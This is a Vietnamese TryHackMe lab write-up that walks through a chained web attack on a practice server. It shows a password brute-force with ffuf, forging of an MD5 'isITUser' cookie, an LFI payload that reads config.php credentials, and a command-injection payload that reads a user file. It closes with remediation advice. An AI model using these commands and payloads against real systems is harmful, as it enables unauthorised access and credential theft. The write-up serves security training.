# 🎫 Support Operations Panel — TryHackMe Write-up

> **Chủ đề:** Login Brute-force · Cookie Tampering (Privilege Escalation) · LFI · Command Injection
> **Độ khó:** Medium
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 16/12/2026

---

## 📌 Tóm tắt (TL;DR)

Mục tiêu của bài là **đăng nhập với quyền admin** và đạt **RCE** để lấy **2 flag** trên server.

Chuỗi khai thác:

1. **Brute-force** mật khẩu tài khoản `help@support.thm` bằng `ffuf` → password `snoopy`.
2. **Cookie tampering**: cookie `isITUser` mang giá trị `md5("false")`; đổi thành `md5("true")` để được xem là IT user → mở khoá **View API** + lộ email `specialadmin@support.thm`.
3. **LFI** tại `dashboard.php?skin=../config` → đọc `config.php`, lộ mật khẩu admin.
4. **Đăng nhập admin** → **Flag 1**.
5. **Command Injection** qua form "System diagnostics" (tham số `sys`) → `;cat /home/ubuntu/user.txt` → **Flag 2**.

---

## 🗺️ Mục lục

1. [Reconnaissance](#1--reconnaissance)
2. [Trang đăng nhập & Brute-force](#2--trang-đăng-nhập--brute-force)
3. [Privilege Escalation qua Cookie](#3--privilege-escalation-qua-cookie)
4. [Local File Inclusion (LFI)](#4--local-file-inclusion-lfi)
5. [Đăng nhập Admin — Flag 1](#5--đăng-nhập-admin--flag-1)
6. [Command Injection — Flag 2](#6--command-injection--flag-2)
7. [Bài học & Cách phòng chống](#7--bài-học--cách-phòng-chống)

---

## 1. 🔍 Reconnaissance

Quét cổng và liệt kê thư mục bằng `nmap` + `feroxbuster`. Server chỉ mở **port 80** nhưng lộ ra khá nhiều endpoint:

![Feroxbuster](images/support-02-ferox.png)

| Endpoint | Status | Ghi chú |
|----------|--------|---------|
| `/config.php` | 200 | File cấu hình (0B khi truy cập trực tiếp) |
| `/info.php` | 200 (22KB) | `phpinfo()` |
| `/dashboard.php` | 302 → index.php | Cần đăng nhập |
| `/includes/`, `/js/`, `/skins/` | 200/301 | Thư mục |
| `/footer.php` | 200 | |
| `/user/0` … `/user/3` | 302 → index.php | Cần đăng nhập |
| `/.htpasswds`, `/server-status` | 403 | Bị chặn |

> 💡 `dashboard.php` và `/user/*` đều redirect về `index.php` → **mọi thứ nằm sau bức tường đăng nhập**. Các endpoint recon được chưa chứa credential nào dùng ngay được.

**Target:** `http://10.48.142.59`

---

## 2. 🔑 Trang đăng nhập & Brute-force

`index.php` là **Support Operations Panel** — yêu cầu *Employee Authentication*:

![Login page](images/support-01-login.png)

Điểm mấu chốt: giao diện **lộ sẵn một email mẫu** `help@support.thm` (và dòng "Contact IT Operations @ help@support.thm"). Có username rồi, chỉ còn thiếu mật khẩu → hướng tới **brute-force**.

Dùng `ffuf` với wordlist `rockyou.txt`, lọc theo kích thước response của trang login thất bại (`-fs 2678`):

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
     -u http://10.48.142.59/index.php \
     -X POST \
     -d "email=help@support.thm&password=FUZZ" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -fs 2678
```

✅ Tìm được mật khẩu: **`snoopy`** → đăng nhập thành công với `help@support.thm`.

---

## 3. 🍪 Privilege Escalation qua Cookie

Sau khi đăng nhập, kiểm tra cookie trong **DevTools → Application → Cookies**:

![Cookies](images/support-03-cookies.png)

| Cookie | Giá trị | Phân tích |
|--------|---------|-----------|
| `PHPSESSID` | `dig6fpbuac0glq5ohdbqe4...` | Session PHP |
| `isITUser` | `68934a3e9455fa72420237...` | **Hash MD5** (32 ký tự) |

Nhận ra `isITUser` là MD5. Thử đối chiếu:

```bash
echo -n "false" | md5sum
# 68934a3e9455fa72420237eb05902327   ← trùng với giá trị cookie
```

➡️ `isITUser = md5("false")` — tức server đang coi ta **không phải** IT user. Giả mạo (forge) thành `md5("true")` để leo quyền:

```bash
echo -n "true" | md5sum
# b326b5062b2f0e69046810717534cb09
```

Đặt lại cookie `isITUser = b326b5062b2f0e69046810717534cb09` rồi reload. Giao diện xác nhận quyền admin, hiện **IT Admin Panel** cùng nút **View API**:

![Administrator Access Confirmed](images/support-04-admin-confirmed.png)

```text
Administrator Access Confirmed
You have successfully authenticated as an administrator.
```

Mở **View API** → lộ thêm một email: **`specialadmin@support.thm`** (tài khoản admin thật sự cần chiếm).

---

## 4. 📂 Local File Inclusion (LFI)

Panel admin có chức năng đổi **skin** qua tham số `skin` trên `dashboard.php`. Tham số này được include trực tiếp → **LFI**, cho phép đọc các file/endpoint đã recon ở bước 1:

```text
http://10.48.142.59/dashboard.php?skin=../config
```

File `config.php` (trước đó trả về 0B khi truy cập trực tiếp vì PHP được thực thi) nay được **include dưới dạng source** và **lộ mật khẩu của admin**.

> ⚠️ **Bẫy nhỏ:** mật khẩu lộ ra bị **dư một ký tự `@`** — cần bỏ đi mới dùng được. Đây là điểm dễ khiến người chơi loay hoay khi login admin cứ báo sai.

---

## 5. 🚩 Đăng nhập Admin — Flag 1

Dùng email `specialadmin@support.thm` + mật khẩu vừa lấy từ `config.php` (nhớ bỏ ký tự `@` thừa) để đăng nhập.

✅ Vào được dashboard admin đầy đủ → nhận **Flag 1**:

```text
THM{****************}   # flag 1 (admin)
```

---

## 6. 💥 Command Injection — Flag 2

Ở góc dưới bên phải dashboard có một **form "System diagnostics"** với 2 lựa chọn khả nghi: **Date** và **Time**. Mở source page thấy form `sysForm` gửi tham số `sys`, giá trị là **lệnh Linux thật**:

![Command Injection source](images/support-05-cmdi.png)

```html
<form method="POST" id="sysForm">
  <select name="sys" onchange="document.getElementById('sysForm').submit();">
    <option value='date'>Date</option>
    <option value='date +"%H:%M:%S"' selected>Time</option>
  </select>
</form>
```

Giá trị `sys` được truyền thẳng vào hàm thực thi hệ thống phía server (dạng `os.system(sys)`), không hề sanitize → **Command Injection**. Ta chỉ cần sửa `value` của `<option>` trong DevTools rồi trigger submit:

```text
date;cat /home/ubuntu/user.txt
```

Server thực thi `date` rồi `cat /home/ubuntu/user.txt`, trả về **Flag 2**:

```text
THM{****************}   # flag 2 (user.txt)
```

> 🎉 Hoàn thành: chiếm admin bằng brute-force + cookie tampering + LFI, rồi RCE qua command injection để lấy flag thứ hai.

---

## 7. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- Thông tin **lộ trên chính giao diện** (email mẫu, "liên hệ IT @ ...") là username sẵn có cho brute-force — luôn để ý footer, placeholder, trang liên hệ.
- Cookie "boolean" kiểu `isITUser` chỉ là `md5("true"/"false")` → **client-side trust**, forge được ngay. Gặp hash lạ trong cookie, luôn thử các giá trị phổ biến (`true/false/0/1/admin`) và kiểm tra bằng `md5sum`.
- LFI (`?skin=../config`) giúp đọc source PHP (vốn ẩn khi gọi trực tiếp) → lộ credential trong file cấu hình.
- Mọi tham số được đẩy vào hàm thực thi hệ thống (`os.system`, `exec`, `date ...`) đều là bề mặt **Command Injection**; nối lệnh bằng `;`, `&&`, `|`.

### Về phía phòng thủ (Remediation)
- **Rate-limit / khoá tài khoản** sau nhiều lần đăng nhập sai; không lộ username/email trên giao diện công khai.
- **Không tin cookie phía client** để phân quyền. Quyền hạn phải lưu server-side (trong session, gắn với user đã xác thực), ký (HMAC) nếu buộc để ở cookie.
- Validate chặt tham số include: **allowlist** tên skin, cấm `../`, không include theo input người dùng.
- Không bao giờ ghép input vào lệnh shell; dùng API thực thi không qua shell + allowlist; chạy service với quyền tối thiểu. Không để credential dạng plaintext trong `config.php`.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
